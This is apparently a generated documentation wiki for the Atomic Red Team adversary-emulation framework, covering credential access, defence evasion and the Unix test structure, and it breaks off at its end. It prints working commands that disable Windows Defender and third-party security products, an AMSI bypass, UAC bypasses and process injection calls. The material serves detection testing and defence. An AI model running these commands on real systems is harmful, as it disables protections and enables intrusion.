Sources: [atomics/T1087.002/T1087.002.yaml:4-46](atomics/T1087.002/T1087.002.yaml), [atomics/T1087.002/T1087.002.yaml:66-233](atomics/T1087.002/T1087.002.yaml)

### Domain Trust Discovery (T1482)

Understanding trust relationships between domains helps adversaries identify potential lateral movement paths. The Atomic Red Team implements several techniques for domain trust discovery:

- **NLTEST**: Uses `nltest /domain_trusts` and `nltest /trusted_domains` to list domain trusts
- **PowerShell**: Uses native cmdlets like `Get-ADDomain` and PowerView functions like `Get-NetDomainTrust`
- **DSQUERY**: Uses `dsquery * -filter "(objectClass=trustedDomain)" -attr *` to enumerate domain trusts
- **AdFind**: Uses `AdFind -gcb -sc trustdmp` to enumerate trusts

Sources: [atomics/T1482/T1482.yaml:4-34](atomics/T1482/T1482.yaml), [atomics/T1482/T1482.yaml:35-65](atomics/T1482/T1482.yaml), [atomics/T1482/T1482.yaml:91-116](atomics/T1482/T1482.yaml)

## Advanced Credential Access Techniques

### AS-REP Roasting (T1558.004)

AS-REP Roasting targets accounts that don't require Kerberos pre-authentication. When these accounts request authentication, an attacker can capture and crack the encrypted portion of the AS-REP response.

#### Atomic Tests for AS-REP Roasting

| Test Name | Description | Tool | GUID |
|-----------|-------------|------|------|
| Rubeus asreproast | Extracts Kerberos pre-auth disabled account hashes | Rubeus | 615bd568-2859-41b5-9aed-61f6a88e48dd |
| Get-DomainUser with PowerView | Identifies domain users with pre-auth not required | PowerView | d6139549-7b72-4e48-9ea1-324fc9bdf88a |
| PowerSharpPack - Kerberoasting | Uses Rubeus through PowerSharpPack | WinPwn | 8c385f88-4d47-4c9a-814d-93d9deec8c71 |

Sources: [atomics/T1558.004/T1558.004.yaml:4-49](atomics/T1558.004/T1558.004.yaml), [atomics/T1558.004/T1558.004.yaml:50-60](atomics/T1558.004/T1558.004.yaml), [atomics/T1558.004/T1558.004.yaml:61-71](atomics/T1558.004/T1558.004.yaml)

### Forced Authentication (T1187)

Forced Authentication involves coercing a system into authenticating to an attacker-controlled service, allowing the attacker to capture authentication credentials.

#### Atomic Tests for Forced Authentication

| Test Name | Description | Tool | GUID |
|-----------|-------------|------|------|
| PetitPotam | Coerces authentication from a remote system | PetitPotam | 485ce873-2e65-4706-9c7e-ae3ab9e14213 |
| PowerSharpPack - InternalMonologue | Retrieves NTLM hashes without touching LSASS | WinPwn | 7f06b25c-799e-40f1-89db-999c9cc84317 |
| RPC Test Connection | Triggers authenticated RPC call to target server | RpcPing | 81cfdd7f-1f41-4cc5-9845-bb5149438e37 |

Sources: [atomics/T1187/T1187.yaml:4-42](atomics/T1187/T1187.yaml), [atomics/T1187/T1187.yaml:43-52](atomics/T1187/T1187.yaml), [atomics/T1187/T1187.yaml:54-73](atomics/T1187/T1187.yaml)

## Workflow and Relationships

Understanding the relationships between different credential access techniques and their supporting discovery methods is crucial for effective security testing.

```mermaid
sequenceDiagram
    participant Adversary
    participant Discovery as "Account Discovery"
    participant Access as "Credential Access"
    participant Evasion as "Data Transfer & Evasion"
    
    Adversary->>Discovery: Enumerate Domain Accounts (T1087.002)
    Adversary->>Discovery: Discover Remote Systems (T1018)
    Adversary->>Discovery: Find System Services (T1007)
    Adversary->>Discovery: Identify Domain Trusts (T1482)
    Adversary->>Discovery: Check Password Policies (T1201)
    Discovery->>Access: Target specific accounts/systems
    
    Access->>Access: OS Credential Dumping (T1003)
    Access->>Access: AS-REP Roasting (T1558.004)
    Access->>Access: Forced Authentication (T1187)
    
    Access->>Evasion: Data Transfer Size Limits (T1030)
    Evasion->>Adversary: Exfiltrate Credentials
```

Sources: [atomics/T1087.002/T1087.002.yaml](atomics/T1087.002/T1087.002.yaml), [atomics/T1018/T1018.yaml](atomics/T1018/T1018.yaml), [atomics/T1007/T1007.yaml](atomics/T1007/T1007.yaml), [atomics/T1482/T1482.yaml](atomics/T1482/T1482.yaml), [atomics/T1201/T1201.yaml](atomics/T1201/T1201.yaml), [atomics/T1003/T1003.yaml](atomics/T1003/T1003.yaml), [atomics/T1558.004/T1558.004.yaml](atomics/T1558.004/T1558.004.yaml), [atomics/T1187/T1187.yaml](atomics/T1187/T1187.yaml), [atomics/T1030/T1030.yaml](atomics/T1030/T1030.yaml)

## Typical Detection Opportunities

When implementing these credential access techniques in a test environment, several key activities can be monitored for detection:

1. **Process Execution**: Monitor for execution of known credential dumping tools (Gsecdump, Mimikatz)
2. **DLL Loading**: Detect loading of suspicious DLLs (keymgr.dll in non-standard contexts)
3. **Registry Modifications**: Watch for changes to Network Provider Registry keys
4. **Memory Access Patterns**: Monitor for processes accessing LSASS memory
5. **Command Line Parameters**: Look for suspicious command-line parameters associated with credential access
6. **Service Creation**: Monitor for creation of new services used for credential access
7. **Authentication Events**: Watch for unexpected authentication attempts, especially to sensitive services

## Summary

The Atomic Red Team implements a comprehensive set of credential access techniques aligned with the MITRE ATT&CK framework. These techniques allow security teams to test their detection and prevention capabilities against common credential theft methods.

The implementation primarily focuses on:
- OS Credential Dumping (T1003) with various methods like Gsecdump and NPPSpy
- Supporting discovery techniques like Domain Account Discovery (T1087.002)
- Advanced techniques like AS-REP Roasting (T1558.004) and Forced Authentication (T1187)

Using these atomic tests, security teams can validate their controls and improve their ability to detect and respond to credential theft attacks in their environments.

---

# Page: Defense Evasion Techniques

# Defense Evasion Techniques

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [atomics/T1003.001/T1003.001.yaml](atomics/T1003.001/T1003.001.yaml)
- [atomics/T1003.002/T1003.002.md](atomics/T1003.002/T1003.002.md)
- [atomics/T1003.002/T1003.002.yaml](atomics/T1003.002/T1003.002.yaml)
- [atomics/T1046/T1046.md](atomics/T1046/T1046.md)
- [atomics/T1046/T1046.yaml](atomics/T1046/T1046.yaml)
- [atomics/T1053.005/T1053.005.yaml](atomics/T1053.005/T1053.005.yaml)
- [atomics/T1055.012/T1055.012.yaml](atomics/T1055.012/T1055.012.yaml)
- [atomics/T1055.012/src/T1055.012-macrocode.txt](atomics/T1055.012/src/T1055.012-macrocode.txt)
- [atomics/T1055/T1055.yaml](atomics/T1055/T1055.yaml)
- [atomics/T1059.005/T1059.005.yaml](atomics/T1059.005/T1059.005.yaml)
- [atomics/T1070.001/T1070.001.yaml](atomics/T1070.001/T1070.001.yaml)
- [atomics/T1078.003/T1078.003.md](atomics/T1078.003/T1078.003.md)
- [atomics/T1078.003/T1078.003.yaml](atomics/T1078.003/T1078.003.yaml)
- [atomics/T1110.003/T1110.003.yaml](atomics/T1110.003/T1110.003.yaml)
- [atomics/T1115/T1115.yaml](atomics/T1115/T1115.yaml)
- [atomics/T1120/T1120.yaml](atomics/T1120/T1120.yaml)
- [atomics/T1135/T1135.md](atomics/T1135/T1135.md)
- [atomics/T1135/T1135.yaml](atomics/T1135/T1135.yaml)
- [atomics/T1204.002/T1204.002.yaml](atomics/T1204.002/T1204.002.yaml)
- [atomics/T1204.002/bin/mirrorblast_emulation.xlsm](atomics/T1204.002/bin/mirrorblast_emulation.xlsm)
- [atomics/T1204.002/src/Mirror Blast.txt](atomics/T1204.002/src/Mirror Blast.txt)
- [atomics/T1204.002/src/test9-GenericPayloadDownload.txt](atomics/T1204.002/src/test9-GenericPayloadDownload.txt)
- [atomics/T1204.002/src/test9-example-payload.txt](atomics/T1204.002/src/test9-example-payload.txt)
- [atomics/T1218/T1218.yaml](atomics/T1218/T1218.yaml)
- [atomics/T1485/T1485.md](atomics/T1485/T1485.md)
- [atomics/T1518.001/T1518.001.md](atomics/T1518.001/T1518.001.md)
- [atomics/T1518.001/T1518.001.yaml](atomics/T1518.001/T1518.001.yaml)
- [atomics/T1518/T1518.md](atomics/T1518/T1518.md)
- [atomics/T1518/T1518.yaml](atomics/T1518/T1518.yaml)
- [atomics/T1548.002/T1548.002.yaml](atomics/T1548.002/T1548.002.yaml)
- [atomics/T1555.003/T1555.003.md](atomics/T1555.003/T1555.003.md)
- [atomics/T1555.003/T1555.003.yaml](atomics/T1555.003/T1555.003.yaml)
- [atomics/T1555/T1555.yaml](atomics/T1555/T1555.yaml)
- [atomics/T1558.003/T1558.003.yaml](atomics/T1558.003/T1558.003.yaml)
- [atomics/T1562.001/T1562.001.yaml](atomics/T1562.001/T1562.001.yaml)
- [atomics/T1564/T1564.yaml](atomics/T1564/T1564.yaml)
- [atomics/T1566.001/T1566.001.yaml](atomics/T1566.001/T1566.001.yaml)

</details>



This page provides detailed technical documentation of how the Atomic Red Team framework implements and tests defense evasion techniques as defined in the MITRE ATT&CK framework. Defense evasion consists of techniques that adversaries use to avoid detection throughout their compromise. For information about credential access techniques, see [Credential Access Techniques](#4.1).

## Overview of Defense Evasion in Atomic Red Team

Defense evasion represents a critical aspect of adversary tactics, consisting of techniques aimed at avoiding detection and bypassing security controls. Atomic Red Team implements dozens of tests across various defense evasion techniques, including disabling security tools, bypassing application control, leveraging signed binaries, and employing process injection methods.

```mermaid
flowchart TD
    subgraph "Defense Evasion Techniques"
        DisableSecurity["Disable/Modify<br/>Security Tools"]
        AMSIBypass["AMSI Bypass"]
        BinaryProxy["Signed Binary<br/>Proxy Execution"]
        ProcessInjection["Process Injection"]
        UAC["UAC Bypass"]
    end

    subgraph "Implementation"
        Tests["Atomic Tests"]
        YAML["YAML Test Definitions"]
        PowerShell["PowerShell Scripts"]
        Binary["Binary Payloads"]
    end

    DisableSecurity --> Tests
    AMSIBypass --> Tests
    BinaryProxy --> Tests
    ProcessInjection --> Tests
    UAC --> Tests
    
    Tests --> YAML
    YAML --> PowerShell
    YAML --> Binary
```

Sources: [atomics/T1562.001/T1562.001.yaml:1-766](), [atomics/T1218/T1218.yaml:1-419](), [atomics/T1055/T1055.yaml:1-418](), [atomics/T1548.002/T1548.002.yaml:1-766]()

## Disabling Security Tools

A primary defense evasion strategy involves disabling or impairing security tools and features to enable further attack stages. Atomic Red Team implements multiple tests targeting common security products and built-in security features.

### Windows Defender Evasion Techniques

Atomic Red Team provides numerous tests for evading or disabling Windows Defender across multiple interfaces:

```mermaid
flowchart LR
    subgraph "Windows Defender Evasion"
        direction TB
        PowerShell["PowerShell<br/>Cmdlets"]
        Registry["Registry<br/>Modifications"]
        WMI["WMI<br/>Interface"]
        Tasks["Scheduled<br/>Tasks"]
        DISM["DISM<br/>Utility"]
    end

    subgraph "Implementation Methods"
        direction TB
        DisableRealtime["Disable<br/>Realtime Monitoring"]
        DisableBehavior["Disable<br/>Behavior Monitoring"]
        ExcludePaths["Set<br/>Exclusion Paths"]
        RemoveDefinitions["Remove<br/>Definitions"]
        DeleteTasks["Delete<br/>Scheduled Tasks"]
    end

    PowerShell --> DisableRealtime
    PowerShell --> DisableBehavior
    PowerShell --> ExcludePaths
    Registry --> DisableRealtime
    WMI --> ExcludePaths
    DISM --> DisableRealtime
    Tasks --> DeleteTasks
    RemoveDefinitions --> DisableRealtime
```

Sources: [atomics/T1562.001/T1562.001.yaml:327-346](), [atomics/T1562.001/T1562.001.yaml:347-364](), [atomics/T1562.001/T1562.001.yaml:365-378](), [atomics/T1562.001/T1562.001.yaml:450-470](), [atomics/T1562.001/T1562.001.yaml:471-492](), [atomics/T1562.001/T1562.001.yaml:493-514](), [atomics/T1562.001/T1562.001.yaml:561-574](), [atomics/T1562.001/T1562.001.yaml:740-766]()

#### PowerShell Cmdlets for Defender Evasion

PowerShell provides direct commands to disable Windows Defender features. These tests manipulate Windows Defender by using PowerShell's `Set-MpPreference` cmdlet to disable key security features:

```powershell
Set-MpPreference -DisableRealtimeMonitoring 1
Set-MpPreference -DisableBehaviorMonitoring 1
Set-MpPreference -DisableScriptScanning 1
Set-MpPreference -DisableBlockAtFirstSeen 1
```

The tests also demonstrate the use of aliases to achieve the same result:

```powershell
Set-MpPreference -drtm $True
Set-MpPreference -dbm $True
Set-MpPreference -dscrptsc $True
Set-MpPreference -dbaf $True
```

Sources: [atomics/T1562.001/T1562.001.yaml:327-346](), [atomics/T1562.001/T1562.001.yaml:649-667]()

#### Registry Modifications for Defender Evasion

Several tests modify the Windows Registry to disable security features:

| Registry Key | Value | Function |
|--------------|-------|----------|
| `HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender` | `DisableAntiSpyware` = 1 | Disable Windows Defender after reboot |
| `HKCU:\Software\Policies\Microsoft\Windows\OOBE` | `DisablePrivacyExperience` = 1 | Disable privacy settings experience |
| `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon` | `AutoAdminLogon` = 1 | Enable automatic admin logon |

Sources: [atomics/T1562.001/T1562.001.yaml:365-378](), [atomics/T1562.001/T1562.001.yaml:670-680](), [atomics/T1562.001/T1562.001.yaml:682-698](), [atomics/T1562.001/T1562.001.yaml:700-713](), [atomics/T1562.001/T1562.001.yaml:714-731]()

#### WMI Interface for Setting Exclusions

The test demonstrates using WMI to set exclusion paths, which allows malware to operate in excluded directories:

```cmd
wmic.exe /Namespace:\\root\Microsoft\Windows\Defender class MSFT_MpPreference call Add ExclusionPath=\"ATOMICREDTEAM\"
```

Sources: [atomics/T1562.001/T1562.001.yaml:752-764]()

#### DISM Utility to Disable Defender

Atomic Red Team includes tests that use the Deployment Image Servicing and Management (DISM) tool to completely remove Windows Defender:

```cmd
Dism /online /Disable-Feature /FeatureName:Windows-Defender /Remove /NoRestart /quiet
```

```powershell
Disable-WindowsOptionalFeature -Online -FeatureName "Windows-Defender-Features" -NoRestart -ErrorAction Ignore
```

Sources: [atomics/T1562.001/T1562.001.yaml:560-574](), [atomics/T1562.001/T1562.001.yaml:732-749]()

#### Manipulating Windows Defender Scheduled Tasks

Tests can delete Windows Defender scheduled tasks to prevent routine operations:

```cmd
schtasks /delete /tn "\Microsoft\Windows\Windows Defender\Windows Defender Scheduled Scan" /f
```

Sources: [atomics/T1562.001/T1562.001.yaml:766-794]()

### Targeting Third-Party Security Products

Atomic Red Team includes tests for disabling various third-party security products:

| Product | Technique | Implementation |
|---------|-----------|----------------|
| Crowdstrike Falcon | Stop service | `systemctl stop falcon-sensor.service` |
| Carbon Black | Unload service | `launchctl unload /Library/LaunchDaemons/com.carbonblack.daemon.plist` |
| Sysmon | Unload filter driver | `fltmc.exe unload SysmonDrv` |
| McAfee DLP | Stop service | `net.exe stop McAfeeDLPAgentService` |

Sources: [atomics/T1562.001/T1562.001.yaml:95-109](), [atomics/T1562.001/T1562.001.yaml:110-124](), [atomics/T1562.001/T1562.001.yaml:164-188](), [atomics/T1562.001/T1562.001.yaml:189-238](), [atomics/T1562.001/T1562.001.yaml:239-275](), [atomics/T1562.001/T1562.001.yaml:305-326](), [atomics/T1562.001/T1562.001.yaml:418-433](), [atomics/T1562.001/T1562.001.yaml:434-450]()

### Killing Protected Processes

The Atomic Red Team includes tests for terminating antimalware-protected processes using specialized tools:

```mermaid
flowchart TD
    subgraph "Protected Process Termination"
        Backstab["Backstab Tool"]
        AdvancedRun["AdvancedRun Tool"]
    end

    subgraph "Target Processes"
        MsSense["MsSense.exe"]
        MsMpEng["MsMpEng.exe"]
        WinDefend["WinDefend"]
    end

    subgraph "Techniques"
        SignedDriver["Use Signed<br/>Microsoft Driver"]
        ElevatedContext["Run in Elevated<br/>Context"]
        EventLog["Kill Event Log<br/>Services"]
    end

    Backstab --> SignedDriver
    AdvancedRun --> ElevatedContext
    
    SignedDriver --> MsSense
    SignedDriver --> MsMpEng
    ElevatedContext --> WinDefend
    EventLog --> WinDefend
```

Sources: [atomics/T1562.001/T1562.001.yaml:575-614](), [atomics/T1562.001/T1562.001.yaml:615-637](), [atomics/T1562.001/T1562.001.yaml:638-647]()

## AMSI Bypass Techniques

Atomic Red Team includes tests for bypassing the Antimalware Scan Interface (AMSI), which is used by Windows to scan scripts and code at runtime:

### AMSI Bypass Methods

The tests demonstrate two primary methods for bypassing AMSI:

1. Setting the `amsiInitFailed` field to true using reflection:

```powershell
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

2. Removing the AMSI Provider registry key:

```powershell
Remove-Item -Path "HKLM:\SOFTWARE\Microsoft\AMSI\Providers\{2781761E-28E0-4109-99FE-B9D127C57AFE}" -Recurse
```

Sources: [atomics/T1562.001/T1562.001.yaml:275-290](), [atomics/T1562.001/T1562.001.yaml:291-304]()

## Signed Binary Proxy Execution

This technique abuses trusted, signed Windows binaries to proxy execution of malicious code. Atomic Red Team implements multiple tests demonstrating this technique:

```mermaid
flowchart LR
    subgraph "Signed Binary Proxy Execution"
        direction TB
        Mavinject["Mavinject.exe"]
        RegCim["Register-CimProvider.exe"]
        InfDefault["InfDefaultInstall.exe"]
        MsEdge["MsEdge.exe"]
        Wlrmdr["Wlrmdr.exe"]
        Protocol["ProtocolHandler.exe"]
        Procdump["ProcDump/Rundll32"]
        DiskShadow["DiskShadow.exe"]
        MSWorkflow["Microsoft.Workflow<br/>Compiler.exe"]
        IE4uinit["IE4uinit.exe"]
        CustomShell["CustomShellHost.exe"]
        Provlaunch["Provlaunch.exe"]
    end

    Mavinject --> |"Inject DLL"| TargetProcess
    RegCim --> |"Execute DLL"| ArbitraryCode
    InfDefault --> |"Execute .inf file"| ArbitraryCommand
    MsEdge --> |"GPU launcher parameter"| Payload
    Wlrmdr --> |"Command parameter"| Execution
    Protocol --> |"Protocol handler"| Document
    Procdump --> |"Dump credentials"| LSASS
    DiskShadow --> |"Script execution"| ScriptFile
    MSWorkflow --> |"Execute .Net assembly"| XML
    IE4uinit --> |"INF processing"| Command
    CustomShell --> |"Binary Execution"| Explorer
    Provlaunch --> |"Registry-based execution"| Command
```

Sources: [atomics/T1218/T1218.yaml:1-32](), [atomics/T1218/T1218.yaml:33-56](), [atomics/T1218/T1218.yaml:57-82](), [atomics/T1218/T1218.yaml:83-110](), [atomics/T1218/T1218.yaml:111-143](), [atomics/T1218/T1218.yaml:144-179](), [atomics/T1218/T1218.yaml:180-211](), [atomics/T1218/T1218.yaml:212-246](), [atomics/T1218/T1218.yaml:247-273](), [atomics/T1218/T1218.yaml:274-333](), [atomics/T1218/T1218.yaml:334-362](), [atomics/T1218/T1218.yaml:363-377](), [atomics/T1218/T1218.yaml:378-404]()

### Process Injection via Mavinject

Uses Windows' built-in `mavinject.exe` to inject a DLL into a running process:

```cmd
mavinject.exe 1000 /INJECTRUNNING "PathToAtomicsFolder\T1218\src\x64\T1218.dll"
```

Sources: [atomics/T1218/T1218.yaml:1-32]()

### DLL Execution via Register-CimProvider

Executes a DLL using the Windows utility `Register-CimProvider.exe`:

```cmd
C:\Windows\SysWow64\Register-CimProvider.exe -Path "PathToAtomicsFolder\T1218\src\Win32\T1218-2.dll"
```

Sources: [atomics/T1218/T1218.yaml:33-56]()

### INF File Execution

Uses `InfDefaultInstall.exe` to execute commands from an INF file:

```cmd
InfDefaultInstall.exe "PathToAtomicsFolder\T1218\src\Infdefaultinstall.inf"
```

Sources: [atomics/T1218/T1218.yaml:57-82]()

### Microsoft Edge for Code Execution

Leverages Microsoft Edge's command-line parameters to execute arbitrary code:

```powershell
& $edgePath --disable-gpu-sandbox --gpu-launcher="C:\\Windows\\System32\\calc.exe &&"
```

Sources: [atomics/T1218/T1218.yaml:378-404]()

### XML-Based Code Execution

Uses Microsoft.Workflow.Compiler to execute code from an XML file:

```powershell
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\microsoft.workflow.compiler.exe "PathToAtomicsFolder\T1218\src\T1218.xml" output.txt
```

Sources: [atomics/T1218/T1218.yaml:111-143](), [atomics/T1218/T1218.yaml:144-179]()

## Process Injection Techniques

Process injection involves placing and executing arbitrary code within the address space of another process. Atomic Red Team implements multiple process injection techniques:

```mermaid
flowchart TD
    subgraph "Process Injection Techniques"
        direction TB
        ShellcodeVBA["Shellcode<br/>via VBA"]
        LSASS["LSASS Injection<br/>via Mimikatz"]
        SectionView["Section View<br/>Injection"]
        VanityFork["Dirty Vanity<br/>Process Fork"]
        RWX["Read-Write-Execute<br/>Injection"]
        UUIDFromStringA["UUIDFromStringA<br/>API Injection"]
        EtwpCreateEtwThread["EtwpCreateEtwThread<br/>Injection"]
        CreateRemoteThread["CreateRemoteThread<br/>Injection"]
    end

    subgraph "Target Processes"
        direction TB
        Notepad["Notepad.exe"]
        Calc["Calc.exe"]
        LSASS_Process["LSASS.exe"]
        Werfault["Werfault.exe"]
    end
    
    ShellcodeVBA --> Notepad
    LSASS --> LSASS_Process
    SectionView --> Notepad
    VanityFork --> Calc
    RWX --> Notepad
    UUIDFromStringA --> Calc
    EtwpCreateEtwThread --> Calc 
    CreateRemoteThread --> Werfault
```

Sources: [atomics/T1055/T1055.yaml:1-44](), [atomics/T1055/T1055.yaml:45-98](), [atomics/T1055/T1055.yaml:99-112](), [atomics/T1055/T1055.yaml:113-131](), [atomics/T1055/T1055.yaml:132-164](), [atomics/T1055/T1055.yaml:165-184](), [atomics/T1055/T1055.yaml:185-209](), [atomics/T1055/T1055.yaml:210-245](), [atomics/T1055/T1055.yaml:246-283](), [atomics/T1055/T1055.yaml:284-318](), [atomics/T1055/T1055.yaml:319-368]()

### VBA Shellcode Execution

Injects shellcode into a newly created process through Microsoft Office VBA macros:

```vba
Private Declare PtrSafe Function CreateThread Lib "kernel32" (ByVal SecurityAttributes As Long, ByVal StackSize As Long, ByVal StartFunction As LongPtr, ByRef Parameter As Long, ByVal CreationFlags As Long, ByRef ThreadID As Long) As LongPtr
Private Declare PtrSafe Function VirtualAlloc Lib "kernel32" (ByVal lpAddress As LongPtr, ByVal dwSize As Long, ByVal flAllocationType As Long, ByVal flProtect As Long) As LongPtr
Private Declare PtrSafe Function RtlMoveMemory Lib "kernel32" (ByVal lDestination As LongPtr, ByRef sSource As Any, ByVal lLength As Long) As LongPtr
```

Sources: [atomics/T1055/T1055.yaml:1-44]()

### Section View Injection

Creates a section object in the local process and maps it into a target process:

```powershell
$notepad = Start-Process notepad -passthru
Start-Process "$PathToAtomicsFolder\T1055\bin\x64\InjectView.exe"
```

Sources: [atomics/T1055/T1055.yaml:99-112]()

### Read-Write-Execute Process Injection

Exploits legitimate PE files with RWX (Read-Write-Execute) sections, avoiding the use of suspicious API calls:

```powershell
$address = (& "$PathToAtomicsFolder\T1055\bin\x64\searchVuln.exe" "$PathToAtomicsFolder\T1055\bin\x64\vuln_dll\" | Out-String | Select-String -Pattern "VirtualAddress: (\w+)").Matches.Groups[1].Value
& "PathToAtomicsFolder\T1055\bin\x64\RWXinjectionLocal.exe" "#{vuln_dll}" $address
```

Sources: [atomics/T1055/T1055.yaml:132-164]()

### Windows API-Based Process Injection

Several tests demonstrate process injection using various Windows APIs:

1. UUIDFromStringA API:
```powershell
$PathToAtomicsFolder\T1055\bin\x64\UuidFromStringA.exe -debug
```

2. EtwpCreateEtwThread API:
```powershell
$PathToAtomicsFolder\T1055\bin\x64\EtwpCreateEtwThread.exe -debug
```

3. CreateRemoteThread API:
```powershell
$process = Start-Process #{spawn_process_path} -passthru
$PathToAtomicsFolder\T1055\bin\x64\CreateRemoteThread.exe -pid $process.Id -debug
```

Sources: [atomics/T1055/T1055.yaml:165-184](), [atomics/T1055/T1055.yaml:185-209](), [atomics/T1055/T1055.yaml:210-245](), [atomics/T1055/T1055.yaml:246-283](), [atomics/T1055/T1055.yaml:284-318]()

## UAC Bypass Techniques

User Account Control (UAC) bypasses allow attackers to elevate privileges without user prompts. Atomic Red Team includes multiple UAC bypass techniques:

### Event Viewer UAC Bypass

Uses a registry modification to hijack the execution flow of Event Viewer:

```cmd
reg.exe add hkcu\software\classes\mscfile\shell\open\command /ve /d "C:\Windows\System32\cmd.exe" /f
cmd.exe /c eventvwr.msc
```

Sources: [atomics/T1548.002/T1548.002.yaml:1-22](), [atomics/T1548.002/T1548.002.yaml:23-42]()

### Fodhelper UAC Bypass

Exploits Windows 10's Features on Demand Helper:

```powershell
New-Item "HKCU:\software\classes\ms-settings\shell\open\command" -Force
New-ItemProperty "HKCU:\software\classes\ms-settings\shell\open\command" -Name "DelegateExecute" -Value "" -Force
Set-ItemProperty "HKCU:\software\classes\ms-settings\shell\open\command" -Name "(default)" -Value "C:\Windows\System32\cmd.exe" -Force
Start-Process "C:\Windows\System32\fodhelper.exe"
```

Sources: [atomics/T1548.002/T1548.002.yaml:43-62](), [atomics/T1548.002/T1548.002.yaml:63-82]()

## Credential-Based Techniques

Atomic Red Team includes techniques for extracting credentials as part of defense evasion strategies:

### Browser Credential Extraction

These tests access and extract credentials stored in various browsers:

```mermaid
flowchart LR
    subgraph "Browser Credential Extraction"
        Chrome["Chrome<br/>Login Data"]
        Firefox["Firefox<br/>Credentials"]
        Edge["Edge<br/>Login Data"] 
        Safari["Safari<br/>Cookies"]
        Opera["Opera<br/>Login Data"]
    end

    subgraph "Tools"
        LaZagne["LaZagne"]
        WebPasswordView["WebBrowserPassView"]
        PowerShell["PowerShell Scripts"]
        PyPyKatz["PyPyKatz"]
        Firepwd["Firepwd.py"]
        BrowserCollector["BrowserCollector"]
        Esentutl["Esentutl.exe"]
    end

    Chrome --> LaZagne
    Chrome --> WebPasswordView
    Chrome --> PowerShell
    Chrome --> Esentutl
    Firefox --> Firepwd
    Firefox --> BrowserCollector
    Firefox --> PyPyKatz
    Edge --> PowerShell
    Safari --> PowerShell
    Opera --> PowerShell
```

Sources: [atomics/T1555.003/T1555.003.yaml:1-22](), [atomics/T1555.003/T1555.003.yaml:37-54](), [atomics/T1555.003/T1555.003.yaml:55-80](), [atomics/T1555.003/T1555.003.yaml:81-106](), [atomics/T1555.003/T1555.003.yaml:107-135](), [atomics/T1555.003/T1555.003.yaml:136-168](), [atomics/T1555.003/T1555.003.yaml:169-196](), [atomics/T1555.003/T1555.003.yaml:197-282](), [atomics/T1555.003/T1555.003.yaml:283-320](), [atomics/T1555.003/T1555.003.yaml:321-343](), [atomics/T1555.003/T1555.003.yaml:344-375](), [atomics/T1555.003/T1555.003.yaml:376-419](), [atomics/T1555.003/T1555.003.yaml:420-471](), [atomics/T1555.003/T1555.003.yaml:472-501]()

## Summary of Defense Evasion Techniques

The Atomic Red Team framework provides comprehensive coverage of defense evasion techniques, allowing security teams to test their detection and prevention capabilities against real-world adversary tactics. The tests span a wide range of methods, from simple registry modifications to sophisticated process injection techniques.

Key observations from the implemented tests:

1. Many defense evasion techniques target security products directly, attempting to disable or bypass them
2. Windows provides multiple interfaces to interact with security features (PowerShell, Command Line, Registry, WMI), giving attackers multiple avenues for evasion
3. Leveraging signed binaries (living off the land) is a prevalent technique for executing malicious code without triggering detections
4. Process injection techniques provide methods to execute code while evading process-based detections
5. UAC bypasses allow attackers to gain elevated privileges without user interaction or detection

The comprehensive tests in Atomic Red Team enable security teams to validate their defenses against these evasion techniques and ensure their security controls can detect and prevent such activities in real-world scenarios.

Sources: [atomics/T1562.001/T1562.001.yaml](), [atomics/T1218/T1218.yaml](), [atomics/T1055/T1055.yaml](), [atomics/T1548.002/T1548.002.yaml](), [atomics/T1555.003/T1555.003.yaml]()

---

# Page: Linux and macOS Techniques

# Linux and macOS Techniques

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [atomics/T1082/T1082.md](atomics/T1082/T1082.md)
- [atomics/T1082/T1082.yaml](atomics/T1082/T1082.yaml)
- [atomics/T1113/T1113.md](atomics/T1113/T1113.md)
- [atomics/T1113/T1113.yaml](atomics/T1113/T1113.yaml)

</details>



This page documents the Linux and macOS specific atomic tests available in the Atomic Red Team repository. These tests allow you to simulate attacker behaviors on Unix-like systems to validate your security controls. For Windows-specific techniques, see [Windows-specific Techniques](#4).

## Overview of Atomic Tests for Unix-like Systems

The Atomic Red Team repository includes numerous tests specifically designed for Linux and macOS environments. These tests simulate various adversary tactics and techniques as mapped to the MITRE ATT&CK framework.

```mermaid
flowchart TD
    subgraph "Linux and macOS Tests"
        LinuxTests["Linux Tests<br>143 Tests"]
        MacOSTests["macOS Tests<br>131 Tests"]
        FreeBSDTests["FreeBSD Tests"]
    end
    
    subgraph "ATT&CK Tactics Categories"
        Discovery["Discovery Techniques"]
        Collection["Collection Techniques"]
        Execution["Execution Techniques"]
        PersistencePrivesc["Persistence & Privilege Escalation"]
        DefenseEvasion["Defense Evasion"]
        CommandControl["Command and Control"]
    end
    
    LinuxTests --> Discovery
    LinuxTests --> Collection
    LinuxTests --> Execution
    LinuxTests --> PersistencePrivesc
    LinuxTests --> DefenseEvasion
    LinuxTests --> CommandControl
    
    MacOSTests --> Discovery
    MacOSTests --> Collection
    MacOSTests --> Execution
    MacOSTests --> PersistencePrivesc
    MacOSTests --> DefenseEvasion
    
    FreeBSDTests --> Discovery
    FreeBSDTests --> Collection
```

Sources: [atomics/T1082/T1082.yaml:20-39](), [atomics/T1082/T1082.yaml:87-114]()

## Atomic Test Structure for Unix-like Systems

Linux and macOS atomic tests follow a consistent YAML structure that defines key components for test execution:

```mermaid
flowchart TD
    YAML["YAML Test Definition"] --> Technique["ATT&CK Technique ID"]
    YAML --> DisplayName["Display Name"]
    YAML --> AtomicTests["Atomic Tests Array"]
    
    AtomicTests --> Test["Atomic Test"]
    Test --> Name["Test Name"]
    Test --> GUID["Auto-Generated GUID"]
    Test --> Description["Description"]
    Test --> Platforms["Supported Platforms<br>linux, macos"]
    Test --> InputArgs["Input Arguments"]
    Test --> Dependencies["Dependencies"]
    Test --> Executor["Executor"]
    
    InputArgs --> ArgName["Argument Name"]
    InputArgs --> ArgDesc["Argument Description"]
    InputArgs --> ArgType["Argument Type"]
    InputArgs --> ArgDefault["Argument Default Value"]
    
    Dependencies --> DepDesc["Dependency Description"]
    Dependencies --> PrereqCmd["Prerequisite Command"]
    Dependencies --> GetPrereqCmd["Get Prerequisite Command"]
    
    Executor --> ExecName["Executor Name<br>(sh, bash)"]
    Executor --> ExecCommand["Command"]
    Executor --> CleanupCmd["Cleanup Command"]
